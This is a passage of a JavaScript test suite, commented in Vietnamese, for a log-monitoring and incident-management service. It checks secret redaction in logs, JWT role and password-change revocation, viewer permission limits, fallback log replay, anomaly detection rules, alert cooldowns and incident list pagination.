  const sentSystemPrompt = await buildServerStatsAiContext({ username: 'viewer', role: 'viewer' });
  assert.match(sentSystemPrompt, /SỐ LIỆU THỰC TẾ TỪ MÁY CHỦ/);
  assert.match(sentSystemPrompt, /123\.456/);
  assert.match(sentSystemPrompt, /không đọc được/, 'KPI lỗi thì phải ghi rõ, không đưa số mặc định');
});

test('Chat qua socket: tạo mục chuông thông báo cho người nhận', async () => {
  const before = db.prepare("SELECT COUNT(*) c FROM thong_bao WHERE nguoi_nhan = 'admin' AND loai = 'SRE_CHAT'").get().c;
  const base = apiBaseUrl.replace('/api/v1', '/socket.io/?EIO=4&transport=polling');
  const open = JSON.parse((await (await fetch(base)).text()).slice(1));
  const url = `${base}&sid=${open.sid}`;
  await fetch(url, { method: 'POST', body: `40${JSON.stringify({ token: viewerToken })}` });
  assert.equal((await (await fetch(url)).text()).slice(0, 2), '40');
  await fetch(url, { method: 'POST', body: `42${JSON.stringify(['sre_chat_send', { content: 'xin chao qua socket', recipient: 'admin' }])}` });

  let after = before;
  for (let i = 0; i < 20 && after === before; i++) {
    await new Promise(r => setTimeout(r, 50));
    after = db.prepare("SELECT COUNT(*) c FROM thong_bao WHERE nguoi_nhan = 'admin' AND loai = 'SRE_CHAT'").get().c;
  }
  assert.equal(after - before, 1, 'Tin gửi qua socket phải tạo 1 thông báo cho người nhận');
  await fetch(url, { method: 'POST', body: '41' }).catch(() => {});
});

test('Log ERROR có điểm bất thường thấp không tạo sự cố', async () => {
  const { broadcastNewLog } = await import('../search-api/index.js');
  const id = `err_low_${Date.now()}`;
  broadcastNewLog({ id, hash_id: id, timestamp: new Date().toISOString(), service: 'svc-low', level: 'ERROR', message: 'loi thuong', anomaly_score: 0.1, is_anomaly: false });
  assert.equal(db.prepare('SELECT COUNT(*) c FROM su_co WHERE id = ?').get(id).c, 0);

  const id2 = `err_high_${Date.now()}`;
  broadcastNewLog({ id: id2, hash_id: id2, timestamp: new Date().toISOString(), service: 'svc-high', level: 'ERROR', message: 'loi bat thuong', anomaly_score: 0.95, is_anomaly: true });
  assert.equal(db.prepare('SELECT COUNT(*) c FROM su_co WHERE id = ?').get(id2).c, 1);
});

// ═══════════════════════════════════════════════════════════════
// NHÓM 11: BẢO MẬT DỮ LIỆU — che secret, JWT token_version
// ═══════════════════════════════════════════════════════════════
test('Che secret: theo tên khóa, trong mảng và trong chuỗi JSON', () => {
  const e = sanitizeLogEntry({
    message: 'login body {"password":"hunter2"}',
    service: 'auth',
    attributes: { password: 'p', api_key: 'sk-live', headers: { authorization: 'eyJabc' }, tokens: ['t1'], list: [{ secret: 'z' }], status: 200 }
  });
  assert.doesNotMatch(e.message, /hunter2/);
  const flat = JSON.stringify(e.attributes);
  for (const leaked of ['"p"', 'sk-live', 'eyJabc', 't1', '"z"']) {
    assert.ok(!flat.includes(leaked), `Lộ secret: ${leaked}`);
  }
  assert.equal(e.attributes.status, 200);
});

test('JWT: role lấy từ DB, tài khoản bị hạ quyền hoặc xóa mất quyền ngay', async () => {
  const auth = (token) => ({ Authorization: `Bearer ${token}` });
  const uname = `tmpadm${Date.now() % 100000}`;
  const created = await reqJson(`${apiBaseUrl}/users`, {
    method: 'POST', headers: auth(adminToken),
    body: JSON.stringify({ username: uname, password: 'matkhau123', displayName: 'Tam', role: 'admin' })
  });
  assert.equal(created.status, 201);
  // Ký token như lúc đăng nhập (tránh bộ giới hạn đăng nhập đã bị test trước dùng hết)
  const { default: jwt } = await import('jsonwebtoken');
  const tmpToken = jwt.sign({ id: created.body.user.id, username: uname, role: 'admin', displayName: 'Tam' }, process.env.JWT_SECRET, { expiresIn: '1h' });
  assert.equal((await reqJson(`${apiBaseUrl}/users`, { headers: auth(tmpToken) })).status, 200);

  const demote = await reqJson(`${apiBaseUrl}/users/${created.body.user.id}`, {
    method: 'PATCH', headers: auth(adminToken), body: JSON.stringify({ role: 'viewer' })
  });
  assert.equal(demote.status, 200);
  assert.equal((await reqJson(`${apiBaseUrl}/users`, { headers: auth(tmpToken) })).status, 403, 'Token cũ không còn quyền admin');
  const selfPromote = await reqJson(`${apiBaseUrl}/users/${created.body.user.id}`, {
    method: 'PATCH', headers: auth(tmpToken), body: JSON.stringify({ role: 'admin' })
  });
  assert.equal(selfPromote.status, 403);

  await reqJson(`${apiBaseUrl}/users/${created.body.user.id}`, { method: 'DELETE', headers: auth(adminToken) });
  const after = await reqJson(`${apiBaseUrl}/anomalies`, { headers: auth(tmpToken) });
  assert.equal(after.status, 403);
  assert.equal(after.body.code, 'TOKEN_INVALID');
});

test('Viewer được giao chỉ tiếp nhận sự cố MỚI, không đổi mức ưu tiên hay kết luận; gỡ push không cần JWT', async () => {
  const id = `vack_${Date.now()}`;
  db.prepare(`INSERT INTO su_co (id, trang_thai, muc_do_uu_tien, ngay_cap_nhat, nguoi_phu_trach) VALUES (?, 'NEW', 'P1', ?, 'viewer')`)
    .run(id, new Date().toISOString());
  const patch = (token, body) => reqJson(`${apiBaseUrl}/anomalies/${id}/status`, {
    method: 'PATCH', headers: { Authorization: `Bearer ${token}` }, body: JSON.stringify(body)
  });
  const ack = await patch(viewerToken, { status: 'ACKNOWLEDGED', priority: 'P4', root_cause: 'x', action_taken: 'y' });
  assert.equal(ack.status, 200);
  const row = db.prepare('SELECT * FROM su_co WHERE id = ?').get(id);
  assert.equal(row.muc_do_uu_tien, 'P1', 'Viewer không được hạ mức ưu tiên');
  assert.equal(row.nguyen_nhan_goc, null);

  const resolved = await patch(adminToken, { status: 'RESOLVED', root_cause: 'rc', action_taken: 'fix' });
  assert.equal(resolved.status, 200);
  const reopen = await patch(viewerToken, { status: 'ACKNOWLEDGED' });
  assert.notEqual(reopen.status, 200, 'Viewer không được mở lại sự cố đã xử lý');
  assert.equal(db.prepare('SELECT trang_thai FROM su_co WHERE id = ?').get(id).trang_thai, 'RESOLVED');

  const badPriority = await patch(adminToken, { status: 'ACKNOWLEDGED', priority: 'P9' });
  assert.notEqual(badPriority.status, 200);
  const adminReopen = await patch(adminToken, { status: 'ACKNOWLEDGED' });
  assert.equal(adminReopen.status, 200);
  assert.equal(db.prepare('SELECT nguoi_xu_ly FROM su_co WHERE id = ?').get(id).nguoi_xu_ly, null, 'Mở lại thì xóa thông tin đã xử lý');

  const deviceToken = `ExponentPushToken[unreg_${Date.now()}]`;
  upsertPushToken({ token: deviceToken, username: 'viewer', platform: 'ios' });
  const unreg = await reqJson(`${apiBaseUrl}/push/unregister`, { method: 'POST', body: JSON.stringify({ token: deviceToken }) });
  assert.equal(unreg.status, 200);
  assert.equal(getPushTokens({ targetUsername: 'viewer' }).some(t => t.token === deviceToken), false);
});

test('Replay dự phòng: dùng create (409 = đã có), log Collector được đưa lại hàng đợi, lỗi vĩnh viễn không chặn hàng chờ', async () => {
  const tag = Date.now();
  const ts = new Date().toISOString();
  luuLogDuPhong({ hash_id: `rp_exist_${tag}`, timestamp: ts, service_name: 'svc', level: 'INFO', message: 'da co' });
  luuLogDuPhong({ hash_id: `rp_bad_${tag}`, timestamp: ts, service_name: 'svc', level: 'INFO', message: 'mapping loi' });
  luuLogDuPhong({ hash_id: `rp_col_${tag}`, timestamp: ts, service_name: 'svc', level: 'ERROR', message: 'tu collector', fallback_source: 'collector' });

  const ops = [];
  const mockClient = {
    bulk: async ({ body }) => {
      const items = [];
      for (let i = 0; i < body.length; i += 2) {
        ops.push(Object.keys(body[i])[0]);
        const id = body[i].create._id;
        if (id === `rp_exist_${tag}`) items.push({ create: { _id: id, status: 409, error: { type: 'version_conflict_engine_exception' } } });
        else if (id === `rp_bad_${tag}`) items.push({ create: { _id: id, status: 400, error: { type: 'mapper_parsing_exception' } } });
        else items.push({ create: { _id: id, status: 201 } });
      }
      return { body: { items } };
    }
  };
  const requeued = [];
  await replayPendingFallbackLogs({ limit: 500, client: mockClient, requeue: async (doc) => { requeued.push(doc); } });

  assert.ok(ops.every(op => op === 'create'), 'Replay không được ghi đè bằng index');
  assert.equal(requeued.filter(d => d.message === 'tu collector').length, 1, 'Log Collector đi lại qua Parser');
  assert.ok(!requeued.some(d => 'fallback_source' in d));
  const pendingIds = layLogDuPhongChuaDongBo(500).map(r => r.id);
  for (const id of [`rp_exist_${tag}`, `rp_bad_${tag}`, `rp_col_${tag}`]) {
    assert.ok(!pendingIds.includes(id), `${id} không còn kẹt trong hàng chờ`);
  }
});

test('Collector từ chối timestamp sai, nhận epoch giây; số ngày lưu trữ âm bị kẹp về 1', async () => {
  const send = (body) => reqJson(`${collectorBaseUrl}/logs`, { method: 'POST', body: JSON.stringify(body) });
  const bad = await send({ timestamp: 'not-a-date', service: 'svc', level: 'INFO', message: 'x' });
  assert.equal(bad.status, 400);
  const parsed = parseLog({ timestamp: 1734680000, service: 'svc', level: 'INFO', message: 'epoch giay' });
  assert.equal(parsed.timestamp, new Date(1734680000 * 1000).toISOString());

  const { clampRetentionDays } = await import('../search-api/cronService.js');
  assert.equal(clampRetentionDays(-5), 1);
  assert.equal(clampRetentionDays('abc'), 30);
  assert.equal(clampRetentionDays(9999), 365);
});

test('Phát hiện: CRITICAL/WARNING được quy chuẩn, từ khóa khớp theo ranh giới từ, hex không tách nhóm sự cố, ML bỏ qua lô toàn mẫu lạ', async () => {
  assert.equal(parseLog({ timestamp: new Date().toISOString(), service: 's', level: 'critical', message: 'db down' }).level, 'FATAL');
  assert.equal(parseLog({ timestamp: new Date().toISOString(), service: 's', level: 'Warning', message: 'slow' }).level, 'WARN');

  assert.equal(checkLogLineSingle({ level: 'INFO', message: 'zoom meeting started in room 4' }).is_anomaly, false);
  assert.equal(checkLogLineSingle({ level: 'INFO', message: 'Database connection pool initialized' }).is_anomaly, false);
  assert.equal(checkLogLineSingle({ level: 'ERROR', message: 'Process killed: OOM' }).is_anomaly, true);

  const { buildIncidentGroupKey } = await import('../search-api/incidentService.js');
  const k1 = buildIncidentGroupKey({ service: 'bgl', message: 'ce sym 2, at 0x0b85eee0, mask 0x05' });
  const k2 = buildIncidentGroupKey({ service: 'bgl', message: 'ce sym 7, at 0x1438f9e0, mask 0x40' });
  assert.equal(k1, k2);

  const { runAnomalyDetection } = await import('../anomaly-engine/index.js');
  const res = await runAnomalyDetection(
    [{ timestamp: new Date().toISOString(), level: 'ERROR', message: 'zzqx unknown widget failure qwv' }],
    { errorRate: { method: 'statistical', is_anomaly: false, count: 12 } }
  );
  assert.equal(res.detections.rule_based.is_anomaly, true, 'Đủ 10 lỗi/phút xuyên lô thì luật tần suất phải bắt');
  assert.equal(res.detections.template_mining.ml_prediction.method, 'ml_not_applicable');
});

test('Sự cố đã leo thang P1 nhưng còn MỚI vẫn nằm trong danh sách theo dõi', async () => {
  const { getTrackedIncidentRecords } = await import('../search-api/incidentService.js');
  const id = `esc_new_${Date.now()}`;
  db.prepare(`INSERT INTO su_co (id, trang_thai, muc_do_uu_tien, ngay_cap_nhat, escalated) VALUES (?, 'NEW', 'P1', ?, 1)`)
    .run(id, new Date().toISOString());
  assert.ok(getTrackedIncidentRecords().some(r => r.id === id));
});

test('Cảnh báo FATAL không bị cooldown chung (đang giãn do lỗi dịch vụ khác) chặn, nhưng vẫn có nhịp riêng', async (t) => {
  const { sendDiscordAlert } = await import('../search-api/alertService.js');
  const saved = { ...alertConfig };
  const webhookUrl = 'http://127.0.0.1:9/fatal-test';
  Object.assign(alertConfig, { discordEnabled: true, discordWebhookUrl: webhookUrl, discordCooldownSeconds: 60 });
  resetAlertBackoff();
  const sent = [];
  t.mock.method(globalThis, 'fetch', async (url, options) => {
    if (url === webhookUrl) sent.push(JSON.parse(options.body));
    return { ok: true, json: async () => ({}) };
  });
  try {
    const ts = new Date().toISOString();
    await sendDiscordAlert({ level: 'ERROR', service: 'svc-a', message: `loi a ${Date.now()}`, timestamp: ts });
    await sendDiscordAlert({ level: 'ERROR', service: 'svc-a', message: `loi a2 ${Date.now()}`, timestamp: ts });
    await sendDiscordAlert({ level: 'FATAL', service: 'svc-b', message: `Out of memory b ${Date.now()}`, timestamp: ts });
    await sendDiscordAlert({ level: 'FATAL', service: 'svc-c', message: `Out of memory c ${Date.now()}`, timestamp: ts });
    assert.equal(sent.length, 2, 'ERROR thứ 2 bị cooldown chặn, FATAL đầu tiên vẫn gửi, FATAL thứ 2 theo nhịp riêng');
    assert.match(sent[1].embeds[0].title, /svc-b/);
  } finally {
    Object.assign(alertConfig, saved);
    resetAlertBackoff();
  }
});

test('Lịch sử chat trả giờ ISO có Z; ô heatmap truy vấn đúng khung giờ Việt Nam', async (t) => {
  db.prepare(`INSERT INTO tin_nhan_noi_bo (id, nguoi_gui, vai_tro, ten_hien_thi, noi_dung, nguoi_nhan, thoi_gian) VALUES (?, 'admin', 'admin', 'Admin', 'gio cu', 'ALL', '2026-12-20 03:15:00')`)
    .run(`msg_tz_${Date.now()}`);
  const hist = await reqJson(`${apiBaseUrl}/chat/messages?peer=ALL&limit=100`, { headers: { Authorization: `Bearer ${adminToken}` } });
  const row = hist.body.find(m => m.noi_dung === 'gio cu');
  assert.equal(row.thoi_gian, '2026-12-20T03:15:00Z');

  const { getHeatmapCellLogs } = await import('../search-api/opensearchQueries.js');
  let sentFilter = null;
  t.mock.method(opensearchClient, 'search', async ({ body }) => {
    sentFilter = body.query.bool.filter;
    return { body: { hits: { total: { value: 321 }, hits: [] } } };
  });
  const res = await getHeatmapCellLogs({ from: '2026-12-13T00:00:00Z', to: '2026-12-20T10:00:00Z', date: '19/12', hour: 14 });
  const cellRange = sentFilter.find(f => f.range?.timestamp?.lt);
  assert.deepEqual(cellRange.range.timestamp, { gte: '2026-12-19T07:00:00.000Z', lt: '2026-12-19T08:00:00.000Z' }, '14h giờ VN = 07h UTC');
  assert.equal(res.total, 321);
});

test('Đổi mật khẩu thu hồi token cũ, thiết bị đang dùng nhận token mới; admin đặt lại mật khẩu cũng thu hồi', async () => {
  const { createUser, loginUser, updateUser } = await import('../search-api/authService.js');
  const uname = `tv_user_${Date.now()}`;
  const created = createUser({ username: uname, password: 'matkhau1', displayName: 'TV User', role: 'viewer' }, 'admin');
  const { token: oldToken } = await loginUser(uname, 'matkhau1');
  const { token: otherDeviceToken } = await loginUser(uname, 'matkhau1');
  const auth = (tk) => ({ headers: { Authorization: `Bearer ${tk}` } });

  assert.equal((await reqJson(`${apiBaseUrl}/notifications`, auth(oldToken))).status, 200);

  const changed = await reqJson(`${apiBaseUrl}/auth/change-password`, {
    method: 'POST', ...auth(oldToken),
    body: JSON.stringify({ currentPassword: 'matkhau1', newPassword: 'matkhau2' })
  });
  assert.equal(changed.status, 200);
  assert.ok(changed.body.token, 'phải trả token mới');
  assert.equal(changed.body.username, undefined, 'không lộ trường nội bộ');

  assert.equal((await reqJson(`${apiBaseUrl}/notifications`, auth(oldToken))).status, 403);
  assert.equal((await reqJson(`${apiBaseUrl}/notifications`, auth(otherDeviceToken))).status, 403);
  assert.equal((await reqJson(`${apiBaseUrl}/notifications`, auth(changed.body.token))).status, 200);

  // Đổi tên hiển thị (không đổi mật khẩu) không được thu hồi token
  updateUser(created.id, { displayName: 'TV User 2' }, { username: 'admin', id: 'x' });
  assert.equal((await reqJson(`${apiBaseUrl}/notifications`, auth(changed.body.token))).status, 200);

  updateUser(created.id, { newPassword: 'matkhau3' }, { username: 'admin', id: 'x' });
  assert.equal((await reqJson(`${apiBaseUrl}/notifications`, auth(changed.body.token))).status, 403);
  const { token: freshToken } = await loginUser(uname, 'matkhau3');
  assert.equal((await reqJson(`${apiBaseUrl}/notifications`, auth(freshToken))).status, 200);
});

// ═══════════════════════════════════════════════════════════════
// NHÓM 12: RÀ SOÁT TỔNG HỢP — kiểm thử hồi quy sau sửa lỗi
// ═══════════════════════════════════════════════════════════════
test('Rà soát lần 2 / đợt A: log dự phòng không mất, viewer không tạo sự cố giả, xóa tài khoản dọn push', async (t) => {
  // A1: dòng đã đánh dấu đồng bộ (do requeue) được lưu lại thì phải quay về trạng thái chờ
  const fbId = `fb_resave_${Date.now()}`;
  luuLogDuPhong({ id: fbId, timestamp: new Date().toISOString(), service: 'svc', level: 'ERROR', message: 'm1', fallback_source: 'collector' });
  db.prepare('UPDATE log_du_phong SET da_dong_bo = 1 WHERE id = ?').run(fbId);
  luuLogDuPhong({ id: fbId, timestamp: new Date().toISOString(), service: 'svc', level: 'ERROR', message: 'm1' });
  const fbRow = db.prepare('SELECT da_dong_bo, raw_payload FROM log_du_phong WHERE id = ?').get(fbId);
  assert.equal(fbRow.da_dong_bo, 0);
  assert.equal(JSON.parse(fbRow.raw_payload).fallback_source, undefined, 'bản Parser thay bản Collector');

  // A4: viewer ghi chú vào ID không có thật -> 404, không tạo dòng su_co
  const viewerHeaders = { Authorization: `Bearer ${viewerToken}` };
  t.mock.method(opensearchClient, 'search', async () => ({ body: { hits: { total: { value: 0 }, hits: [] } } }));
  const fake = await reqJson(`${apiBaseUrl}/anomalies/fake_incident_x/notes`, {
    method: 'POST', headers: viewerHeaders,
    body: JSON.stringify({ note: 'x', type: 'RESOLUTION', snapshot: { level: 'FATAL', message: 'gia mao' } })
  });
  assert.equal(fake.status, 404);
  assert.equal(db.prepare("SELECT COUNT(*) AS c FROM su_co WHERE id = 'fake_incident_x'").get().c, 0);

  // Viewer không ghi đè được snapshot của sự cố có thật, và không đặt được loại RESOLUTION
  const realId = `real_inc_${Date.now()}`;
  const origSnap = JSON.stringify({ id: realId, service: 'pay', environment: 'production', level: 'ERROR', message: 'that' });
  db.prepare("INSERT INTO su_co (id, trang_thai, ngay_cap_nhat, tom_tat_log) VALUES (?, 'NEW', ?, ?)").run(realId, new Date().toISOString(), origSnap);
  const ok = await reqJson(`${apiBaseUrl}/anomalies/${realId}/notes`, {
    method: 'POST', headers: viewerHeaders,
    body: JSON.stringify({ note: 'ghi chu', type: 'RESOLUTION', snapshot: { environment: 'staging', level: 'FATAL' } })
  });
  assert.equal(ok.status, 200);
  assert.equal(ok.body.note.type, 'NOTE');
  assert.equal(db.prepare('SELECT tom_tat_log FROM su_co WHERE id = ?').get(realId).tom_tat_log, origSnap);

  // A2: xóa tài khoản thì xóa luôn mã push của tài khoản đó
  const { createUser, deleteUser, updateUser } = await import('../search-api/authService.js');
  const u = createUser({ username: `del_${Date.now()}`, password: 'matkhau1', role: 'viewer' }, 'admin');
  upsertPushToken({ token: 'ExponentPushToken[del-test]', username: u.username, platform: 'ios' });
  deleteUser(u.id, { username: 'admin', id: 'x' });
  assert.equal(getPushTokens({ targetUsername: u.username }).length, 0);

  // B11: admin không tự đặt lại mật khẩu ở trang quản lý tài khoản
  const admin = db.prepare("SELECT id, ten_dang_nhap FROM nguoi_dung WHERE vai_tro = 'admin' LIMIT 1").get();
  assert.throws(() => updateUser(admin.id, { newPassword: 'matkhau9' }, { id: admin.id, username: admin.ten_dang_nhap }), /Đổi mật khẩu/);
});

test('Rà soát lần 2 / đợt B-C: SLA theo giờ tạo, báo cáo ngày, giãn cảnh báo, chuẩn hóa log, sự cố ma, giả lập', async (t) => {
  const { enrichAnomaliesWithIncidentState } = await import('../search-api/incidentService.js');
  const { generate24hDigestData } = await import('../search-api/cronService.js');
  const { sendEmailAlert } = await import('../search-api/alertService.js');

  // SLA: log replay mang timestamp cũ 1 giờ nhưng sự cố vừa tạo -> chưa leo thang
  const oldTs = new Date(Date.now() - 60 * 60 * 1000).toISOString();
  const corr = correlateAnomalyToIncident({ id: `replay_old_${Date.now()}`, timestamp: oldTs, service: 'replay-svc', level: 'ERROR', message: `replay unique ${Date.now()}`, environment: 'production' });
  const escalated = await checkAndEscalateOverdueIncidents({ escalateMinutes: 15 });
  assert.equal(escalated.some(e => e.id === corr.incidentId), false, 'SLA tính từ lúc tạo sự cố, không từ timestamp log');

  // Báo cáo ngày: đếm tổng thật và dùng ngưỡng 0.7
  let digestBody = null;
  t.mock.method(opensearchClient, 'search', async ({ body }) => {
    digestBody = body;
    return { body: { hits: { total: { value: 216000 } }, aggregations: {} } };
  });
  const digest = await generate24hDigestData();
  assert.equal(digestBody.track_total_hits, true);
  assert.equal(digestBody.aggs.anomaly_count.filter.range.anomaly_score.gte, 0.7);
  assert.equal(digest.totalLogs, 216000);

  // Giãn cảnh báo: bão lỗi liên tục thì giãn cách không tự về 0 sau 10 phút
  resetAlertBackoff();
  markChannelAlertSent('email', 0);
  markChannelAlertSent('email', 1000); // backoffLevel = 2
  const prevCfg = { ...alertConfig };
  Object.assign(alertConfig, { emailEnabled: true, smtpUser: 'u', smtpPass: 'p', receiverEmail: 'r@x', emailFatalOnly: false });
  try {
    // lỗi liên tục mỗi phút trong 11 phút: lần nào cũng bị chặn (chưa đủ cooldown) nên không gửi thật
    for (let m = 1; m <= 11; m++) {
      const now = 1000 + m * 60 * 1000;
      const origNow = Date.now;
      Date.now = () => now;
      try { await sendEmailAlert({ level: 'ERROR', service: 's', message: 'x' }); } finally { Date.now = origNow; }
    }
  } finally {
    Object.assign(alertConfig, prevCfg);
  }
  assert.ok(getEffectiveCooldownMs('email') > 300 * 1000, 'Đang có bão lỗi thì giãn cách phải giữ, không về mức cơ bản');
  resetAlertBackoff();

  // Chuẩn hóa log: attributes không bị lồng đôi, Collector nhận ERR/CRIT/severity
  const parsed = parseLog({ timestamp: new Date().toISOString(), service: 'a', level: 'INFO', message: 'm', attributes: { ip: '1.2.3.4' } });
  assert.equal(parsed.attributes.ip, '1.2.3.4');
  assert.equal(parsed.attributes.attributes, undefined);
  const base = { timestamp: new Date().toISOString(), service: 'a', message: 'm' };
  assert.equal(validateLogPayload({ ...base, level: 'ERR' }), null);
  assert.equal(validateLogPayload({ ...base, level: 'crit' }), null);
  assert.equal(validateLogPayload({ ...base, severity: 'TRACE' }), null);
  assert.match(validateLogPayload({ ...base, level: 'BANANA' }), /không hợp lệ/);

  // Bộ đếm lỗi theo phút bỏ qua log tồn đọng cũ
  const tracker = createErrorRateTracker();
  const nowMs = Date.now();
  const stale = Array.from({ length: 30 }, () => ({ level: 'ERROR', timestamp: new Date(nowMs - 60 * 60 * 1000).toISOString() }));
  assert.equal(tracker.record(stale, nowMs).count, 0);

  // Sự cố ma: log lặp cũ đã rơi khỏi related_log_ids vẫn gộp vào sự cố cha theo group_key
  const gTs = Date.now();
  const parent = { id: `ghost_parent_${gTs}`, timestamp: new Date(gTs - 5000).toISOString(), service: 'ghost-svc', level: 'ERROR', message: `ghost pattern ${gTs}`, environment: 'production' };
  correlateAnomalyToIncident(parent);
  correlateAnomalyToIncident({ ...parent, id: `ghost_child_${gTs}`, timestamp: new Date(gTs).toISOString() });
  db.prepare('UPDATE su_co SET related_log_ids = ? WHERE id = ?').run(JSON.stringify([parent.id]), parent.id); // mô phỏng bị cắt 50 ID
  const merged = enrichAnomaliesWithIncidentState([
    { ...parent, id: `ghost_child_${gTs}`, timestamp: new Date(gTs).toISOString() },
    parent
  ]);
  assert.equal(merged.length, 1);
  assert.equal(merged[0].id, parent.id);

  // Trình giả lập chỉ dành cho admin
  const sim = await reqJson(`${apiBaseUrl}/simulator/generate`, { method: 'POST', headers: { Authorization: `Bearer ${viewerToken}` }, body: JSON.stringify({ count: 5 }) });
  assert.equal(sim.status, 403);
});

test('Danh sách sự cố lọc theo máy chủ: khớp status_counts dù có hơn 200 sự cố NEW leo thang mới hơn; phân trang offset', async (t) => {
  t.mock.method(opensearchClient, 'search', async () => { throw new Error('offline'); });
  const tag = `lst_${Date.now()}`;
  const env = 'development';
  const insert = db.prepare(`
    INSERT INTO su_co (id, trang_thai, muc_do_uu_tien, ngay_cap_nhat, nguoi_phu_trach, tom_tat_log, escalated)
    VALUES (?, ?, 'P2', ?, ?, ?, ?)
  `);
  const snap = JSON.stringify({ service: 'svc-list', environment: env, level: 'ERROR', message: 'list test', anomaly_score: 0.8 });
  const oldIso = new Date(Date.now() - 2 * 60 * 60 * 1000).toISOString();
  for (let i = 0; i < 3; i++) insert.run(`${tag}_ack_${i}`, 'ACKNOWLEDGED', oldIso, null, snap, 0);
  for (let i = 0; i < 5; i++) insert.run(`${tag}_res_${i}`, 'RESOLVED', oldIso, null, snap, 0);
  insert.run(`${tag}_asg_0`, 'NEW', oldIso, 'viewer', snap, 0);
  insert.run(`${tag}_asg_1`, 'RESOLVED', oldIso, 'viewer', snap, 0);
  const newIso = new Date().toISOString();
  for (let i = 0; i < 250; i++) insert.run(`${tag}_esc_${i}`, 'NEW', newIso, null, snap, 1);

  const asAdmin = { headers: { Authorization: `Bearer ${adminToken}` } };
  const q = (qs) => reqJson(`${apiBaseUrl}/anomalies?environment=${env}&${qs}`, asAdmin);

  const ack = await q('status=ACKNOWLEDGED');
  assert.equal(ack.status, 200);
  assert.equal(ack.body.anomalies.length, ack.body.status_counts.ACKNOWLEDGED);
  assert.equal(ack.body.total, ack.body.status_counts.ACKNOWLEDGED);
  assert.ok(ack.body.anomalies.every(a => a.incident_status === 'ACKNOWLEDGED'));
  assert.equal(ack.body.anomalies.filter(a => String(a.id).startsWith(tag)).length, 3);

  const res = await q('status=RESOLVED');
  assert.equal(res.body.total, res.body.status_counts.RESOLVED);
  assert.ok(res.body.anomalies.every(a => a.incident_status === 'RESOLVED'));

  const assigned = await q('assigned=any');
  assert.equal(assigned.body.total, assigned.body.status_counts.assigned);
  assert.ok(assigned.body.anomalies.some(a => a.id === `${tag}_asg_1`), 'Sự cố đã gán và đã đóng vẫn có trong danh sách đã gán');
  assert.equal(Object.values(assigned.body.assignee_counts).reduce((s, n) => s + n, 0), assigned.body.total);

  const mine = await reqJson(`${apiBaseUrl}/anomalies?environment=${env}&assigned=me`, { headers: { Authorization: `Bearer ${viewerToken}` } });
  assert.equal(mine.body.total, mine.body.status_counts.assigned_to_me);
  assert.ok(mine.body.anomalies.every(a => a.incident_status !== 'RESOLVED'));

  const page1 = await q('status=NEW&size=50');
  const page2 = await q('status=NEW&size=50&offset=50');
  assert.equal(page1.body.anomalies.length, 50);
  assert.equal(page1.body.has_more, true);
  const ids1 = new Set(page1.body.anomalies.map(a => a.id));
  assert.ok(page2.body.anomalies.every(a => !ids1.has(a.id)), 'Trang 2 không trùng trang 1');
  assert.equal(page1.body.total, page1.body.status_counts.NEW);

  const legacy = await q('');
  assert.equal(legacy.status, 200);
  assert.equal(legacy.body.has_more, undefined, 'Không có tham số lọc thì giữ cách trả cũ');
});

test('Log FATAL không có từ khóa vẫn được chấm điểm ≥ 0.75 để thành sự cố; ERROR và log đã có điểm cao giữ nguyên', async () => {
  const { markFatalAsAnomaly } = await import('../anomaly-engine/rule-based/detector.js');
  const fatal = markFatalAsAnomaly({ level: 'FATAL', message: 'ciod: Error creating node map from file' });
  assert.equal(fatal.is_anomaly, true);
  assert.ok(fatal.anomaly_score >= 0.75);
  assert.equal(fatal.rule_triggered, 'LEVEL_FATAL');
  assert.equal(markFatalAsAnomaly({ level: 'FATAL', message: 'x', anomaly_score: 0.97, rule_triggered: 'oom' }).anomaly_score, 0.97);
  assert.equal(markFatalAsAnomaly({ level: 'FATAL', message: 'x', rule_triggered: 'oom' }).rule_triggered, 'oom');
  const err = markFatalAsAnomaly({ level: 'ERROR', message: 'HTTP 500' });
  assert.equal(err.is_anomaly, undefined, 'ERROR không tự thành bất thường');
  assert.equal(checkLogLineSingle({ level: 'FATAL', message: 'ciod: Error creating node map' }).is_anomaly, false, 'Luật đánh giá benchmark không đổi');
});

test('Gom sự cố: log đến trễ không kéo last_seen lùi; log ngoài khoảng sự cố tạo sự cố riêng', async () => {
  const { correlateAnomalyToIncident } = await import('../search-api/incidentService.js');
  const tag = `late_${Date.now()}`;
  const base = Date.parse('2026-12-23T11:20:00.000Z');
  const mk = (n, offsetMin) => ({ id: `${tag}_${n}`, timestamp: new Date(base + offsetMin * 60000).toISOString(), service: `svc-${tag}`, environment: 'production', level: 'FATAL', message: 'Database connection failed at node 7', anomaly_score: 0.9 });
  const row = id => db.prepare('SELECT first_seen, last_seen, occurrence_count FROM su_co WHERE id = ?').get(id);

  const first = correlateAnomalyToIncident(mk('a', 0));
  assert.equal(correlateAnomalyToIncident(mk('b', 20)).incidentId, first.incidentId);
  const late = correlateAnomalyToIncident(mk('c', -5));
  assert.equal(late.incidentId, first.incidentId, 'Log trễ 5 phút vẫn thuộc sự cố');
  const r = row(first.incidentId);
  assert.equal(r.last_seen, new Date(base + 20 * 60000).toISOString(), 'last_seen giữ mốc muộn nhất');
  assert.equal(r.first_seen, new Date(base - 5 * 60000).toISOString(), 'first_seen lùi về log sớm nhất');
  assert.equal(r.occurrence_count, 3);

  const old = correlateAnomalyToIncident(mk('d', -120));
  assert.notEqual(old.incidentId, first.incidentId, 'Log cũ hơn 2 giờ không gom vào sự cố mới hơn');
  assert.equal(row(first.incidentId).last_seen, new Date(base + 20 * 60000).toISOString());
});
